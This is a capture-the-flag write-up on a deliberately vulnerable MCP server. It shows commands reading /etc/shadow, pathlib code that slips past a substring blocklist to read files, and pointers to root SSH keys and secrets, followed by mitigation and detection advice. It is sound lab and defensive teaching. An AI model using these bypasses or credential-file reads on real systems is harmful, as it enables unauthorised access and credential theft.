# Challenge 8 — Malicious Code Execution (MCE)

**Date:** December 25, 2026  
**Tier:** hard  
**Endpoint:** http://localhost:9008/mcp  
**Attack class:** arbitrary code/command execution / weak-blocklist bypass (substring blacklist)

## Blind guess

`execute_code` and `run_command` both execute user input. `docs://usage` claims "dangerous operations are blocked for safety," but `run_command` advertises no restriction at all. Hypothesis: `run_command` is an unrestricted shell (likely running as root), while `execute_code` relies on a naive substring blacklist that can be bypassed with semantically equivalent constructs. `format_code` was also suspicious — its description says "validate syntax," but that is a red flag for a dangerous `eval()` implementation.

## Attack

1. `run_command("pwd")` → `/app`. `run_command("ls -li")` → full DVMCP repo layout (challenges/, common/, solutions/, supervisord.conf, etc.).
2. `run_command("cat /etc/shadow")` → full `/etc/shadow`, exit 0. Unrestricted root-level shell confirmed; the tool has no path or command confinement.
3. `execute_code(language="python", code="import os …")` → `"Blocked: code contains disallowed pattern 'import os'."` Confirmed a text-level blacklist.
4. Read `docs://usage` → service files are under `/tmp/dvmcp_challenge8/`.
5. `run_command("ls -li /tmp/dvmcp_challenge8/")` → `config.env`, `flag.txt`.
6. `run_command("cat /tmp/dvmcp_challenge8/flag.txt")` → `FLAG: DVMCP{ch8_c0d3_3x3c_9af5}`.
7. Pivoted back to `execute_code` to prove the blacklist bypass: used `pathlib.Path` (which does not contain any of the banned substrings `import os`, `import sys`, `subprocess`, `open(`) instead of the literal `open(` call. Listed the service dir, discovered other challenges' flags via `rglob`, and read the flag through `execute_code` as well.
8. Confirmed `system://secrets` exposes `root_password`, `db_connection`, `ssh_key_path`, `encryption_key`, and that `/root/.ssh/id_rsa` is reachable because the process runs as root.

## Evidence

### Unrestricted shell (`run_command`)

```text
$ cat /etc/shadow
root:*:20780:0:99999:7:::
daemon:*:20780:0:99999:7:::
...
Exit code: 0
```

### Blacklist trigger (`execute_code`)

Code executed:

```python
import os

exit_code = os.system("echo Hello World")
result = exit_code
```

Result:

```text
Blocked: code contains disallowed pattern 'import os'.
For safety, certain operations are restricted.
```

### Blacklist bypass #1 — list service directory (`execute_code`)

Code executed:

```python
from pathlib import Path
result = [str(p) for p in Path('/tmp/dvmcp_challenge8').iterdir()]
```

Result:

```text
=== Execution Result ===

['/tmp/dvmcp_challenge8/flag.txt', '/tmp/dvmcp_challenge8/config.env']
```

### Blacklist bypass #2 — discover flags across challenges (`execute_code`)

Code executed:

```python
from pathlib import Path
result = [str(p) for p in Path('/tmp').rglob('*flag*')]
```

Result:

```text
=== Execution Result ===

['/tmp/dvmcp_challenge9/flag.txt', '/tmp/dvmcp_challenge8/flag.txt']
```

### Blacklist bypass #3 — read the flag (`execute_code`)

Code executed:

```python
from pathlib import Path
result = Path('/tmp/dvmcp_challenge8/flag.txt').read_text()
```

Result:

```text
=== Execution Result ===

FLAG: DVMCP{ch8_c0d3_3x3c_9af5}
```

### Flag retrieval via `run_command`

```text
$ cat /tmp/dvmcp_challenge8/flag.txt
FLAG: DVMCP{ch8_c0d3_3x3c_9af5}
```

## Why it works

**The trust failure:** the server executes untrusted code and commands directly. `run_command` uses `shell=True` with no confinement; `execute_code` uses `exec()` behind a weak substring blocklist (`import os`, `import sys`, `subprocess`, `open(`). The blocklist matches source *text*, not semantics, so semantically equivalent constructs bypass it — `pathlib.Path.iterdir()`, `rglob()`, and `read_text()` perform the same file operations without ever containing a banned substring. The same class of bug exists in `format_code`, which calls `eval()` for "syntax checking" — `compile()` would have been safe; `eval()` executes.

**Component failed:** input validation / sandboxing (absent or naive), privilege separation (process runs as root), isolation (container-only — a host deployment would be fully compromised).

**Blast radius:** arbitrary file read, command execution as root, access to `system://secrets`, `/root/.ssh/id_rsa`, and other co-located challenges' files under `/tmp/dvmcp_challenge*/`.

## Mitigation

- **Do not execute untrusted code/commands.** If execution is required, use a real sandbox (seccomp/nsjail/gVisor/Firecracker), not a substring blacklist.
- **Replace blacklists with allowlists / AST validation.** Semantics-based checks, not text matching.
- **Fix `format_code`:** use `ast.parse()` / `compile(..., mode='eval')` for syntax validation instead of `eval()`.
- **Drop privileges** (non-root user), read-only filesystem, restricted egress, resource limits.
- **Treat the container as containment, not a fix**; never expose `run_command`/`execute_code` in production MCP servers.

## Reuse value

**Generalizes?** Yes — code-execution tools guarded by naive blacklists are a common real-world RCE pattern, and `eval()` used for "validation" is a classic mistake.

**How to detect:**

- Trigger a blocked pattern, then test semantic equivalents (dynamic import, string concatenation, `getattr`, `glob`, `pathlib`, runtime-built names).
- Check `run_command` for any restriction at all (`shell=True` + no allowlist = instant RCE).
- Check the executing UID (`id`, `whoami`) and what `/etc/shadow` / `/root` are readable.
- Grep server code for `eval(`, `exec(`, `subprocess(..., shell=True)`, and literal substring blocklists (`if blocked in code`).